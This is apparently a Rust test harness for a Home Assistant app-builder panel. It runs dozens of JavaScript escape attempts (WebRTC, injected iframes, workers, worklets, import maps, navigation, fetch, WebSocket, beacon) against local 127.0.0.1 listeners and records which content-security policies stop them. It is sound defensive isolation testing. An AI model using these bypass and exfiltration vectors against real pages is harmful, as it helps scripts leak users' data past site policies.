//! Experiment and regression record: can an app page reach any host, over ICE (STUN) or HTTP,
//! from inside the real panel's frames, by WebRTC, a child frame, an insertion path, a worker, a
//! worklet, an import map or a navigation (architecture section 7, page integrity)?
//!
//! The ground truth is a local UDP socket per case and a local HTTP server: a packet or a request
//! line that reaches either left the page. The host page is served from 127.0.0.1, a secure
//! context, so worklets and service workers exist. Each attack runs in these pages: `h2` is the
//! published page (head prefix, bootstrap and script policy) in the real `panel.js`; `one policy`
//! is the same page without the script policy, the previous round; `before` is the policy before
//! that (`script-src 'unsafe-inline'`, no bootstrap); `bare` has no policy and no outer
//! `frame-src`, so it shows each attack can reach the instrument; `h2 no outer` is the published
//! page with the outer frame's `frame-src` removed, which attributes what that layer stops; and
//! `workers` runs the worker attacks with workers allowed.
//!
//! Cases run concurrently and wait for events: each attack step ends on its own load, error or
//! promise signal, and a packet or request ends the wait for a leak. Only "nothing left" has no
//! event, so it waits a quiet window measured from how long the attack's own positive control
//! (the same attack in the `bare` page, where it must leak) took to reach the server after the
//! attack ended.
//! An attack whose API the browser lacks is reported as not applicable and not run.
#![allow(clippy::disallowed_methods)]

use std::collections::BTreeMap;
use std::path::PathBuf;
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use futures_util::StreamExt;
use harness::assets::{
    BOOTSTRAP_JS, HEAD_PREFIX, MARK_CLASSIC, MARK_IMPORTMAP, MARK_MODULE, PAGE_OPEN,
};
use harness::browser::{Chrome, ChromeConfig, find_chromium};
use harness::page::{SCRIPT_POLICY_OPEN, compose};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::{TcpListener, UdpSocket};
use tokio::sync::Notify;

/// Pages in flight at once, measured on four CPUs (the CI container's): six took 30 s, eight 24 s
/// and sixteen 20 s, so eight keeps the load moderate.
const PARALLEL: usize = 8;
/// The most an attack is waited on to report done.
const REPORT_LIMIT: Duration = Duration::from_secs(8);
/// The most a leak that must happen is waited for.
const LEAK_LIMIT: Duration = Duration::from_secs(10);
/// An attack's quiet window is this many times what its own control took, and never less than
/// the floor.
const QUIET_FACTOR: u32 = 3;
const QUIET_FLOOR: Duration = Duration::from_millis(300);

/// The head prefix before this policy: inline scripts allowed, no bootstrap.
const BEFORE_PREFIX: &str = "<meta charset=\"utf-8\"><meta http-equiv=\"Content-Security-Policy\" content=\"default-src 'none'; script-src 'unsafe-inline' data:; style-src 'unsafe-inline'; img-src data: blob:; font-src data:; media-src data: blob:; connect-src 'none'; frame-src 'none'; child-src 'none'; worker-src 'none'; object-src 'none'; manifest-src 'none'; form-action 'none'; base-uri 'none'\"><meta name=\"viewport\" content=\"width=device-width, initial-scale=1\">";

fn panel_js() -> String {
    let p = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .join("../../../custom_components/app_builder/frontend/panel.js");
    std::fs::read_to_string(&p)
        .unwrap_or_else(|e| panic!("{}: {e}", p.display()))
        .replace("\r\n", "\n")
}

fn js_str(s: &str) -> String {
    serde_json::to_string(s)
        .expect("string")
        .replace("</", "<\\/")
}

/// Code every attack page starts with. The UDP port and the two URLs are filled per case.
const APP_PRELUDE: &str = r#"
const UP = @@UP@@, HTTP = @@HTTP@@, WS = @@WS@@;
const cfg = { iceServers: [{ urls: 'stun:127.0.0.1:' + UP }] };
const rep = (x) => { try { top.postMessage({ rep: String(x) }, '*'); } catch (e) {} };
// A step that has a terminal event waits for it, up to BOUND; one that has none is followed by
// the test's quiet window, which starts once the attack reports done.
const BOUND = 5000;
const fired = new WeakSet();
// Load events skip the window, so the document's capture phase is where they all pass.
for (const ev of ['load', 'error']) document.addEventListener(ev, (e) => fired.add(e.target), true);
const settled = (target, label, events = ['load', 'error']) => new Promise((res) => {
  if (fired.has(target)) { res(); return; }
  const t = setTimeout(() => { rep('no signal from ' + label); res(); }, BOUND);
  const end = () => { clearTimeout(t); res(); };
  for (const ev of events) target.addEventListener(ev, end, { once: true });
});
// Nothing to wait for when the page refused to insert the element.
const after = (el, label, events) => (el && el.isConnected ? settled(el, label, events) : undefined);
// Nothing announces that the frame may take focus, so a step that needs it retries after a turn.
const retry = () => new Promise((r) => setTimeout(r, 20));
const step = async (label, f) => {
  try { const r = await f(); rep(label + ': ' + (r === undefined ? 'ran' : r)); }
  catch (e) { rep(label + ': ' + (e && e.name) + ' ' + (e && e.message)); }
};
async function ice(C) {
  if (typeof C !== 'function') return 'no constructor (' + typeof C + ')';
  const pc = new C(cfg); pc.createDataChannel('x');
  await pc.setLocalDescription(await pc.createOffer());
  return 'offer made';
}
const viaWindow = (w) => ice(w.RTCPeerConnection);
const CHILD_JS = '(async()=>{try{top.postMessage({rep:"child ran"},"*")}catch(e){}try{const pc=new RTCPeerConnection(' + JSON.stringify(cfg) + ');pc.createDataChannel("x");await pc.setLocalDescription(await pc.createOffer());}catch(e){}try{fetch("' + HTTP + '/child",{mode:"no-cors"})}catch(e){}})()';
const CHILD = '<script>' + CHILD_JS + '<\/script>';
const attr = (s) => s.replace(/&/g, '&amp;').replace(/"/g, '&quot;');
const IFR = '<iframe srcdoc="' + attr(CHILD) + '"></iframe>';
const DATA_CHILD = 'data:text/html,' + encodeURIComponent(CHILD);
const WORKER_JS = '(async()=>{const say=(m)=>{try{postMessage(m)}catch(e){}};say("worker ran");try{const C=self.RTCPeerConnection;if(C){const pc=new C(' + JSON.stringify(cfg) + ');pc.createDataChannel("x");await pc.setLocalDescription(await pc.createOffer());}}catch(e){}try{new WebSocket("' + WS + '/worker-ws")}catch(e){say("worker WebSocket "+e.name)}try{await fetch("' + HTTP + '/worker",{mode:"no-cors"});say("worker fetched")}catch(e){say("worker fetch "+e.name)}})()';
// Relays the worker's reports and returns once its last one (the fetch) or an error arrives. A
// shared worker cannot post to the page from this script, so it has no signal to wait for.
const heard = (w) => new Promise((res) => {
  const t = setTimeout(() => { rep('no signal from the worker'); res('made'); }, BOUND);
  const end = () => { clearTimeout(t); res('made'); };
  w.onmessage = (e) => { rep(String(e.data)); if (/^worker fetch/.test(String(e.data))) end(); };
  if (w.port) w.port.onmessage = w.onmessage;
  w.onerror = end;
  if (!(w instanceof Worker)) end();
});
const D = document.getElementById('d'), S = document.getElementById('s');
const frame = (setup) => new Promise((res, rej) => {
  let f;
  try { f = document.createElement('iframe'); } catch (e) { rej(e); return; }
  const t = setTimeout(() => { rep('no signal from the iframe'); res(f); }, BOUND);
  f.onload = () => { clearTimeout(t); res(f); };
  try { setup(f); document.body.append(f); } catch (e) { clearTimeout(t); rej(e); }
});
let f;
// Only a frame is waited on: an object or embed with blocked content fires no event. Where the
// published page refuses an insertion, `el` is whatever stood there.
async function probe(el) {
  if (el instanceof HTMLIFrameElement) await after(el, 'frame');
  await step('window.length', () => String(window.length));
  await step('window[0]', () => viaWindow(window[0]));
  await step('frames[0]', () => viaWindow(window.frames[0]));
  if (el) {
    await step('contentWindow', () => viaWindow(el.contentWindow));
    await step('contentDocument', () => String(el.contentDocument));
  }
}
"#;

/// (name, markup in the body, code). Each runs as the app's module script.
const ATTACKS: &[(&str, &str, &str)] = &[
    (
        "direct",
        "",
        "await step('RTCPeerConnection', () => ice(RTCPeerConnection));",
    ),
    (
        "webkit",
        "",
        "await step('webkitRTCPeerConnection', () => ice(webkitRTCPeerConnection));",
    ),
    (
        "computed",
        "",
        "await step(\"window['RTC' + 'PeerConnection']\", () => ice(window['RTC' + 'PeerConnection']));",
    ),
    (
        "redefine",
        "",
        "await step('defineProperty', () => { Object.defineProperty(window, 'RTCPeerConnection', { value: 1 }); return typeof RTCPeerConnection; }); await step('redefine innerHTML', () => { Object.defineProperty(Element.prototype, 'innerHTML', { set() {} }); return 'redefined'; });",
    ),
    (
        "child-blank",
        "",
        "await step('iframe', async () => { f = await frame(() => {}); return 'made'; }); await probe(f); await step('contentDocument.write', () => { f.contentDocument.write(CHILD); return 'wrote'; });",
    ),
    (
        "child-srcdoc",
        "",
        "await step('iframe srcdoc', async () => { f = await frame((x) => { x.srcdoc = CHILD; }); return 'made'; }); await probe(f);",
    ),
    (
        "child-srcdoc-boot",
        "",
        "await step('iframe srcdoc with the bootstrap', async () => { f = await frame((x) => { x.srcdoc = '<script>' + BOOT + '<\\/script>' + CHILD; }); return 'made'; }); await probe(f);",
    ),
    (
        "child-data",
        "",
        "await step('iframe data:', async () => { f = await frame((x) => { x.src = DATA_CHILD; }); return 'made'; }); await probe(f);",
    ),
    (
        "child-blob",
        "",
        "await step('iframe blob: object URL', async () => { f = await frame((x) => { x.src = URL.createObjectURL(new Blob([CHILD], { type: 'text/html' })); }); return 'made'; }); await probe(f);",
    ),
    (
        "create-ns",
        "",
        "await step('createElementNS iframe', () => { f = document.createElementNS('http://www.w3.org/1999/xhtml', 'IFRAME'); f.srcdoc = CHILD; document.body.append(f); return 'made'; }); await probe(f);",
    ),
    (
        "custom-builtin",
        "",
        "await step('customized built-in iframe', () => { class F extends HTMLIFrameElement {} customElements.define('a-b', F, { extends: 'iframe' }); f = new F(); f.srcdoc = CHILD; document.body.append(f); return 'made'; }); await probe(f);",
    ),
    (
        "innerhtml",
        "",
        "await step('innerHTML', () => { D.innerHTML = IFR; return 'set'; }); await probe(D.firstElementChild);",
    ),
    (
        "outerhtml",
        "",
        "await step('outerHTML', () => { S.outerHTML = IFR; return 'set'; }); await probe(D.firstElementChild);",
    ),
    (
        "adjacent",
        "",
        "await step('insertAdjacentHTML', () => { D.insertAdjacentHTML('beforeend', IFR); return 'set'; }); await probe(D.lastElementChild);",
    ),
    (
        "contextual",
        "",
        "await step('createContextualFragment', () => { document.body.append(document.createRange().createContextualFragment(IFR)); return 'appended'; }); await probe(document.body.lastElementChild);",
    ),
    (
        "domparser-adopt",
        "",
        "await step('DOMParser then adopt', () => { const doc = new DOMParser().parseFromString(IFR, 'text/html'); document.body.append(document.adoptNode(doc.body.firstChild)); return 'appended'; }); await probe(document.querySelector('iframe'));",
    ),
    (
        "domparser-xml",
        "",
        "await step('DOMParser xml then adopt', () => { const doc = new DOMParser().parseFromString('<iframe xmlns=\"http://www.w3.org/1999/xhtml\" srcdoc=\"' + attr(CHILD).replace(/</g, '&lt;') + '\"/>', 'application/xml'); document.body.append(document.adoptNode(doc.documentElement)); return 'appended'; }); await probe(document.querySelector('iframe'));",
    ),
    (
        "template-clone",
        "",
        "await step('template content clone', () => { const t = document.createElement('template'); t.innerHTML = IFR; document.body.append(t.content.cloneNode(true)); return 'appended'; }); await probe(document.querySelector('iframe'));",
    ),
    (
        "sethtmlunsafe",
        "",
        "await step('setHTMLUnsafe', () => { D.setHTMLUnsafe(IFR); return 'set'; }); await probe(D.firstElementChild);",
    ),
    (
        "parsehtmlunsafe",
        "",
        "await step('Document.parseHTMLUnsafe then adopt', () => { const doc = Document.parseHTMLUnsafe(IFR); document.body.append(document.adoptNode(doc.body.firstChild)); return 'appended'; }); await probe(document.querySelector('iframe'));",
    ),
    (
        "create-document",
        "",
        "await step('createDocument with an iframe root', () => { const doc = document.implementation.createDocument('http://www.w3.org/1999/xhtml', 'iframe', null); const el = doc.documentElement; el.setAttribute('srcdoc', CHILD); document.body.append(document.adoptNode(el)); return 'appended'; }); await probe(document.querySelector('iframe'));",
    ),
    (
        "execcommand",
        "",
        "await step('execCommand insertHTML', async () => { const ed = document.createElement('div'); ed.contentEditable = 'true'; document.body.append(ed); let why = ''; for (let i = 0; i < 100; i++) { ed.focus(); const r = document.createRange(); r.selectNodeContents(ed); getSelection().removeAllRanges(); getSelection().addRange(r); if (document.execCommand('insertHTML', false, IFR)) return 'inserted'; why = [document.hasFocus(), String(document.activeElement && document.activeElement.nodeName), document.queryCommandEnabled('insertHTML')].join(','); await retry(); } return 'not inserted (' + why + ')'; }); await probe(document.querySelector('iframe'));",
    ),
    (
        "xslt",
        "",
        "await step('XSLT transformToFragment', () => { if (typeof XSLTProcessor !== 'function') return 'no XSLTProcessor'; const esc = (s) => s.replace(/&/g, '&amp;').replace(/</g, '&lt;'); const xsl = new DOMParser().parseFromString('<xsl:stylesheet version=\"1.0\" xmlns:xsl=\"http://www.w3.org/1999/XSL/Transform\"><xsl:output method=\"html\"/><xsl:template match=\"/\"><xsl:element name=\"iframe\"><xsl:attribute name=\"srcdoc\">' + esc(CHILD) + '</xsl:attribute></xsl:element></xsl:template></xsl:stylesheet>', 'application/xml'); const p = new XSLTProcessor(); p.importStylesheet(xsl); const src = new DOMParser().parseFromString('<r/>', 'application/xml'); document.body.append(p.transformToFragment(src, document)); return 'appended'; }); await probe(document.querySelector('iframe'));",
    ),
    (
        "shadow-dsd",
        "",
        "await step('setHTMLUnsafe declarative shadow root', () => { D.setHTMLUnsafe('<div><template shadowrootmode=\"open\">' + IFR + '</template></div>'); return 'set'; }); await probe(D.firstElementChild && D.firstElementChild.shadowRoot && D.firstElementChild.shadowRoot.firstElementChild);",
    ),
    (
        "document-write",
        "",
        "await step('document.write', () => { document.write(IFR); return 'wrote'; }); await probe(document.querySelector('iframe'));",
    ),
    (
        "markup-iframe",
        "<iframe id=\"m\" srcdoc=\"&lt;script&gt;top.postMessage({rep:'markup child ran'},'*')&lt;/script&gt;\"></iframe>",
        "await probe(document.getElementById('m'));",
    ),
    (
        "frames",
        "",
        "await probe(null); await step('frames.length', () => String(window.frames.length)); for (const k of ['contentWindow', 'contentDocument']) await step(k + ' getter', () => String(Reflect.apply(Object.getOwnPropertyDescriptor(HTMLIFrameElement.prototype, k).get, {}, []))); await step('getSVGDocument', () => String(Reflect.apply(HTMLObjectElement.prototype.getSVGDocument, {}, [])));",
    ),
    (
        "object-data",
        "",
        "await step('object data:', () => { f = document.createElement('object'); f.data = DATA_CHILD; document.body.append(f); return 'made'; }); await probe(f);",
    ),
    (
        "object-innerhtml",
        "",
        "await step('innerHTML object', () => { D.innerHTML = '<object data=\"' + HTTP + '/object\"></object><object type=\"text/html\" data=\"' + DATA_CHILD + '\"></object>'; return 'set'; }); await probe(D.lastElementChild);",
    ),
    (
        "embed",
        "",
        "await step('innerHTML embed', () => { D.innerHTML = '<embed src=\"' + HTTP + '/embed\"><embed type=\"text/html\" src=\"' + DATA_CHILD + '\">'; return 'set'; }); await probe(D.lastElementChild);",
    ),
    (
        "window-open",
        "",
        "await step('window.open', () => String(window.open(HTTP + '/open')));",
    ),
    (
        "worker",
        "",
        "await step('Worker blob:', () => { return heard(new Worker(URL.createObjectURL(new Blob([WORKER_JS])))); });",
    ),
    (
        "worker-data",
        "",
        "await step('Worker data:', () => { return heard(new Worker('data:text/javascript,' + encodeURIComponent(WORKER_JS))); });",
    ),
    (
        "shared-worker",
        "",
        "await step('SharedWorker blob:', () => { return heard(new SharedWorker(URL.createObjectURL(new Blob([WORKER_JS])))); });",
    ),
    (
        "meta-refresh",
        "",
        "await step('meta refresh', () => { const m = document.createElement('meta'); m.httpEquiv = 'refresh'; m.content = '0;url=' + HTTP + '/meta'; document.head.append(m); return 'added'; });",
    ),
    (
        "navigate",
        "",
        "await step('location.href', () => { setTimeout(() => { location.href = HTTP + '/href'; }, 50); return 'set'; });",
    ),
    (
        "script-src",
        "",
        "let s; await step('script src', () => { s = document.createElement('script'); s.src = HTTP + '/script.js'; document.head.append(s); return 'added'; }); await after(s, 'script');",
    ),
    (
        "svg-script",
        "",
        "let s; await step('svg script href', () => { s = document.createElementNS('http://www.w3.org/2000/svg', 'script'); s.setAttribute('href', HTTP + '/svg.js'); document.body.append(s); return 'added'; }); await after(s, 'svg script');",
    ),
    (
        "ctxfrag-script",
        "",
        "let s; await step('createContextualFragment script src', () => { const frag = document.createRange().createContextualFragment('<script src=\"' + HTTP + '/frag.js\"><\\/script>'); s = frag.firstChild; document.body.append(frag); return 'appended'; }); await after(s, 'fragment script');",
    ),
    (
        "modulepreload",
        "",
        "let l; await step('link modulepreload', () => { l = document.createElement('link'); l.rel = 'modulepreload'; l.href = HTTP + '/mp.js'; document.head.append(l); return 'added'; }); await after(l, 'link');",
    ),
    (
        "link-innerhtml",
        "",
        "await step('innerHTML link', () => { D.innerHTML = '<link rel=\"modulepreload\" href=\"' + HTTP + '/mp2.js\">'; return 'set'; }); await after(D.querySelector('link'), 'link');",
    ),
    (
        "dyn-import",
        "",
        "await step('import()', () => import(HTTP + '/imp.js').then(() => 'imported'));",
    ),
    (
        "fetch",
        "",
        "await step('fetch', () => fetch(HTTP + '/fetch', { mode: 'no-cors' }).then(() => 'fetched'));",
    ),
    (
        "websocket",
        "",
        "let w; await step('WebSocket', () => { w = new WebSocket(WS + '/ws'); return 'made'; }); if (w) await settled(w, 'WebSocket', ['open', 'error', 'close']);",
    ),
    (
        "beacon",
        "",
        "await step('sendBeacon', () => String(navigator.sendBeacon(HTTP + '/beacon', 'x')));",
    ),
    (
        "img",
        "",
        "let i; await step('img', () => { i = new Image(); i.src = HTTP + '/img'; document.body.append(i); return 'added'; }); await after(i, 'img');",
    ),
    (
        "paint-worklet",
        "",
        "await step('paintWorklet.addModule', () => CSS.paintWorklet.addModule(HTTP + '/paint.js').then(() => 'added'));",
    ),
    (
        "audio-worklet",
        "",
        "await step('audioWorklet.addModule', () => new AudioContext().audioWorklet.addModule(HTTP + '/audio.js').then(() => 'added'));",
    ),
    (
        "offline-audio-worklet",
        "",
        "await step('OfflineAudioContext audioWorklet.addModule', () => new OfflineAudioContext(1, 128, 44100).audioWorklet.addModule(HTTP + '/offline.js').then(() => 'added'));",
    ),
    (
        "layout-worklet",
        "",
        "await step('layoutWorklet.addModule', () => CSS.layoutWorklet ? CSS.layoutWorklet.addModule(HTTP + '/layout.js').then(() => 'added') : 'no layoutWorklet');",
    ),
    (
        "animation-worklet",
        "",
        "await step('animationWorklet.addModule', () => CSS.animationWorklet ? CSS.animationWorklet.addModule(HTTP + '/anim.js').then(() => 'added') : 'no animationWorklet');",
    ),
    (
        "shared-storage-worklet",
        "",
        "await step('sharedStorage.worklet.addModule', () => window.sharedStorage ? window.sharedStorage.worklet.addModule(HTTP + '/ss.js').then(() => 'added') : 'no sharedStorage');",
    ),
    (
        "worklet-data-import",
        "",
        "await step('paintWorklet data: module importing a host', () => CSS.paintWorklet.addModule('data:text/javascript,' + encodeURIComponent('import \"' + HTTP + '/nested.js\";')).then(() => 'added'));",
    ),
    (
        "service-worker",
        "",
        "await step('serviceWorker.register', () => navigator.serviceWorker ? navigator.serviceWorker.register(HTTP + '/sw.js').then(() => 'registered') : 'no serviceWorker');",
    ),
    (
        "data-import",
        "",
        "await step('import() of a data: module importing a host', () => import('data:text/javascript,' + encodeURIComponent('import \"' + HTTP + '/dimp.js\";')).then(() => 'imported'));",
    ),
    (
        "page-importmap",
        "RAW:<script type=\"text/ab-importmap\">{\"imports\":{\"leakx\":\"@@HTTP@@/map.js\"},\"scopes\":{\"data:\":{\"leaky\":\"@@HTTP@@/scope.js\"}}}</script>",
        "await step('import() of a name in a page import map', () => import('leakx').then(() => 'imported'));",
    ),
    // The page's own module runs before the app's script, so its request is out before this ends.
    (
        "page-importmap-static",
        "RAW:<script type=\"text/ab-importmap\">{\"imports\":{\"leakz\":\"@@HTTP@@/static.js\"}}</script><script type=\"text/ab-module\">import \"leakz\";</script>",
        "",
    ),
    (
        "css",
        "",
        "let s; await step('css url', () => { s = document.createElement('style'); s.textContent = '@import url(' + HTTP + '/import.css); body{background:url(' + HTTP + '/bg.png)}'; document.head.append(s); return 'added'; }); await after(s, 'style');",
    ),
];

#[derive(Clone, Copy, PartialEq, Eq)]
enum Page {
    H2,
    /// The published page of the previous round: the head prefix and bootstrap, no script policy.
    H2One,
    Before,
    Bare,
    /// The previous policy with workers allowed, to see whether `connect-src` holds inside one.
    Workers,
}

#[derive(Clone, Copy)]
struct Variant {
    name: &'static str,
    page: Page,
    /// Whether the panel's outer frame keeps its `frame-src 'none'`.
    outer: bool,
    /// The attacks this page runs; `None` runs them all.
    only: Option<&'static [&'static str]>,
}

const VARIANTS: [Variant; 6] = [
    Variant {
        name: "h2",
        page: Page::H2,
        outer: true,
        only: None,
    },
    Variant {
        name: "one policy",
        page: Page::H2One,
        outer: true,
        only: None,
    },
    Variant {
        name: "before",
        page: Page::Before,
        outer: true,
        only: None,
    },
    Variant {
        name: "bare",
        page: Page::Bare,
        outer: false,
        only: None,
    },
    Variant {
        name: "h2 no outer",
        page: Page::H2,
        outer: false,
        only: None,
    },
    Variant {
        name: "workers",
        page: Page::Workers,
        outer: true,
        only: Some(&["worker", "worker-data", "shared-worker"]),
    },
];

/// What leaked in each comparison page, as measured in Chromium 156. `h2` leaks nothing.
const BEFORE_LEAKS: &[&str] = &[
    "adjacent",
    "child-srcdoc",
    "computed",
    "contextual",
    "create-document",
    "custom-builtin",
    "direct",
    "domparser-adopt",
    "domparser-xml",
    "execcommand",
    "innerhtml",
    "outerhtml",
    "parsehtmlunsafe",
    "sethtmlunsafe",
    "shadow-dsd",
    "template-clone",
    "webkit",
    "xslt",
];
const BARE_LEAKS: &[&str] = &[
    "adjacent",
    "audio-worklet",
    "beacon",
    "child-blob",
    "child-data",
    "child-srcdoc",
    "computed",
    "contextual",
    "create-document",
    "css",
    "ctxfrag-script",
    "custom-builtin",
    "data-import",
    "direct",
    "domparser-adopt",
    "domparser-xml",
    "dyn-import",
    "embed",
    "execcommand",
    "fetch",
    "img",
    "innerhtml",
    "link-innerhtml",
    "meta-refresh",
    "modulepreload",
    "navigate",
    "object-data",
    "object-innerhtml",
    "offline-audio-worklet",
    "outerhtml",
    "page-importmap",
    "page-importmap-static",
    "paint-worklet",
    "parsehtmlunsafe",
    "script-src",
    "sethtmlunsafe",
    "shadow-dsd",
    "svg-script",
    "template-clone",
    "webkit",
    "websocket",
    "worker",
    "worker-data",
    "worklet-data-import",
    "xslt",
];
const ONE_POLICY_LEAKS: &[&str] = &[
    "audio-worklet",
    "offline-audio-worklet",
    "page-importmap",
    "page-importmap-static",
    "paint-worklet",
    "worklet-data-import",
];
const H2_NO_OUTER_LEAKS: &[&str] = &["meta-refresh", "navigate"];
const WORKERS_LEAKS: &[&str] = &[];
const NAVIGATES: &[&str] = &["meta-refresh", "navigate"];
/// Attacks whose first step the published page refuses on the spot, by the bootstrap.
const REFUSED_IN_H2: &[&str] = &[
    "child-blank",
    "child-srcdoc",
    "child-srcdoc-boot",
    "child-data",
    "child-blob",
    "create-ns",
    "custom-builtin",
    "innerhtml",
    "outerhtml",
    "adjacent",
    "contextual",
    "domparser-adopt",
    "domparser-xml",
    "template-clone",
    "sethtmlunsafe",
    "parsehtmlunsafe",
    "create-document",
    "execcommand",
    "xslt",
    "shadow-dsd",
    "document-write",
    "object-data",
    "object-innerhtml",
    "embed",
    "script-src",
    "svg-script",
    "ctxfrag-script",
    "modulepreload",
    "link-innerhtml",
];

/// What leaks in a page: the attacks that must reach the host there, and no others.
fn expected_leaks(v: &Variant) -> &'static [&'static str] {
    match (v.page, v.outer) {
        (Page::H2, true) => &[],
        (Page::Before, _) => BEFORE_LEAKS,
        (Page::Bare, _) => BARE_LEAKS,
        (Page::H2, false) => H2_NO_OUTER_LEAKS,
        (Page::H2One, _) => ONE_POLICY_LEAKS,
        (Page::Workers, _) => WORKERS_LEAKS,
    }
}

/// Attacks that use an API some browsers lack: (attack, the API, a test that it exists). Chrome
/// removes features by default over time (156 removes XSLT where its field trials say so), and
/// an attack on an API that is not there has nothing to show.
const NEEDS: &[(&str, &str, &str)] = &[
    (
        "xslt",
        "XSLTProcessor",
        "typeof XSLTProcessor === 'function'",
    ),
    (
        "paint-worklet",
        "CSS.paintWorklet",
        "!!(window.CSS && CSS.paintWorklet)",
    ),
    (
        "worklet-data-import",
        "CSS.paintWorklet",
        "!!(window.CSS && CSS.paintWorklet)",
    ),
    (
        "layout-worklet",
        "CSS.layoutWorklet",
        "!!(window.CSS && CSS.layoutWorklet)",
    ),
    (
        "animation-worklet",
        "CSS.animationWorklet",
        "!!(window.CSS && CSS.animationWorklet)",
    ),
    (
        "audio-worklet",
        "AudioContext.audioWorklet",
        "typeof AudioContext === 'function' && 'audioWorklet' in AudioContext.prototype",
    ),
    (
        "offline-audio-worklet",
        "OfflineAudioContext.audioWorklet",
        "typeof OfflineAudioContext === 'function' && 'audioWorklet' in OfflineAudioContext.prototype",
    ),
    (
        "shared-storage-worklet",
        "window.sharedStorage",
        "!!window.sharedStorage",
    ),
    (
        "service-worker",
        "navigator.serviceWorker",
        "!!navigator.serviceWorker",
    ),
];

/// The attacks in [`NEEDS`] whose API this browser lacks, with the API, found on a page served
/// the way the cases are (a secure context, where the worklets and service workers exist).
async fn absent_apis(chrome: &Chrome, server: &Server) -> Vec<(&'static str, &'static str)> {
    let tests = NEEDS
        .iter()
        .map(|(_, _, test)| format!("() => {test}"))
        .collect::<Vec<_>>()
        .join(", ");
    let page = chrome.new_page().await.expect("page");
    page.goto(server.host(usize::MAX, "<!doctype html><title>apis</title>".into()))
        .await
        .expect("probe page");
    let have: Vec<bool> = page
        .evaluate(format!(
            "JSON.stringify([{tests}].map((t) => {{ try {{ return Boolean(t()); }} catch (e) {{ return false; }} }}))"
        ))
        .await
        .expect("the API probe ran")
        .as_str()
        .and_then(|s| serde_json::from_str(s).ok())
        .expect("the API probe answered");
    page.close().await;
    NEEDS
        .iter()
        .zip(have)
        .filter(|(_, present)| !present)
        .map(|(&(attack, api, _), _)| (attack, api))
        .collect()
}

/// The attack page, composed by the real composer, then changed for the comparison pages.
fn app_page(page: Page, markup: &str, code: &str, up: u16, http: &str, ws: &str) -> String {
    let prelude = APP_PRELUDE
        .replace("@@UP@@", &up.to_string())
        .replace("@@HTTP@@", &js_str(http))
        .replace("@@WS@@", &js_str(ws));
    // `RAW:` markup stands for page bytes that got past the composer: it goes into the composed page.
    let (raw, markup) = match markup.strip_prefix("RAW:") {
        Some(r) => (r.replace("@@HTTP@@", http), ""),
        None => (String::new(), markup),
    };
    let html = format!(
        "<!doctype html><html lang=\"en\"><head><title>a</title></head><body><div id=\"d\"><span id=\"s\"></span></div>{markup}<script type=\"module\">const BOOT = {boot};{prelude}\ntry {{ {code} }} catch (e) {{ rep('threw ' + e.name + ' ' + e.message); }}\nrep('done');</script></body></html>",
        boot = js_str(BOOTSTRAP_JS),
    );
    let mut files = BTreeMap::new();
    files.insert("index.html".to_string(), html.into_bytes());
    let composed = compose(&files).expect("the attack page composes").replacen(
        "<div id=\"d\">",
        &format!("{raw}<div id=\"d\">"),
        1,
    );
    // The comparison pages had no script policy after the prefix.
    let at = PAGE_OPEN.len() + HEAD_PREFIX.len();
    assert!(
        composed[at..].starts_with(SCRIPT_POLICY_OPEN),
        "the script policy follows the head prefix"
    );
    let end = at + composed[at..].find("\">").expect("the policy's end") + 2;
    let composed_old = format!("{}{}", &composed[..at], &composed[end..]);
    let tag = |t: &str| format!("<script type=\"{t}\">");
    let unmark = |s: String| {
        s.replace(&tag(MARK_CLASSIC), "<script>")
            .replace(&tag(MARK_MODULE), &tag("module"))
            .replace(&tag(MARK_IMPORTMAP), &tag("importmap"))
    };
    match page {
        Page::H2 => composed,
        Page::H2One => composed_old,
        Page::Before => unmark(composed_old.replacen(HEAD_PREFIX, BEFORE_PREFIX, 1)),
        Page::Bare => unmark(composed_old.replacen(HEAD_PREFIX, "<meta charset=\"utf-8\">", 1)),
        Page::Workers => unmark(composed_old.replacen(
            HEAD_PREFIX,
            &BEFORE_PREFIX.replace("worker-src 'none'", "worker-src blob: data:"),
            1,
        )),
    }
}

/// The real panel element against a fake `hass` that serves `app` as the published page.
fn host_page(panel: &str, app: &str) -> String {
    let panel = panel.replace("</script", "<\\/script");
    format!(
        "<!doctype html><html><head><style>app-builder-panel{{display:block;height:600px}}</style></head><body><script>
window.__rx = [];
const waiting = [];
addEventListener('message', (e) => {{
  if (!e.data || e.data.rep === undefined) return;
  __rx.push(e.data.rep);
  for (const w of waiting.splice(0)) w();
}});
// Resolves with the reports once one is 'done' or `n` are in (a page that navigates away never
// says done), and after `ms` whatever came.
window.__finished = (n, ms) => new Promise((res) => {{
  const t = setTimeout(() => res(JSON.stringify(__rx)), ms);
  const check = () => {{
    if (!__rx.includes('done') && __rx.length < n) {{ waiting.push(check); return; }}
    clearTimeout(t);
    res(JSON.stringify(__rx));
  }};
  check();
}});
const PAGE = {app};
window.startPanel = () => {{
  const el = document.createElement('app-builder-panel');
  document.body.append(el);
  el.panel = {{ title: 'App', config: {{ app_id: 'a1', builder_url: '/b' }} }};
  el.hass = {{
    themes: {{ darkMode: true }}, locale: {{ language: 'en', time_zone: 'server' }},
    connection: {{
      sendMessagePromise(msg) {{
        if (msg.type === 'app_builder/app/page') return Promise.resolve({{ name: 'App', html: PAGE }});
        if (msg.type === 'app_builder/app/session') return Promise.resolve({{ app: {{ id: 'a1', name: 'App', version: 1 }}, user: {{ id: 'u', name: 'Alex', is_admin: false }}, config: {{ time_zone: 'UTC', units: {{}}, currency: 'USD', country: 'US' }} }});
        if (msg.type === 'app_builder/app/states') return Promise.resolve({{ states: [] }});
        return Promise.resolve({{}});
      }},
      connected: true, addEventListener() {{}}, removeEventListener() {{}}, subscribeMessage() {{ return Promise.resolve(() => {{}}); }},
    }},
  }};
}};
</script><script>{panel}</script></body></html>",
        app = js_str(app),
    )
}

struct Server {
    port: u16,
    /// Each request line with the moment it arrived.
    hits: Arc<Mutex<Vec<(Instant, String)>>>,
    /// Host pages served at `/h<tag>`, so each case runs in a secure context (`127.0.0.1`), as
    /// Home Assistant over HTTPS or on localhost does; worklets and service workers exist only there.
    pages: Arc<Mutex<BTreeMap<String, String>>>,
    /// Told when a request or a packet arrives, so a case waits for its leak rather than a time.
    arrived: Arc<Notify>,
}

impl Server {
    fn host(&self, tag: usize, html: String) -> String {
        let path = format!("/h{tag}");
        if let Ok(mut p) = self.pages.lock() {
            p.insert(path.clone(), html);
        }
        format!("http://127.0.0.1:{}{path}", self.port)
    }
}

async fn serve() -> Server {
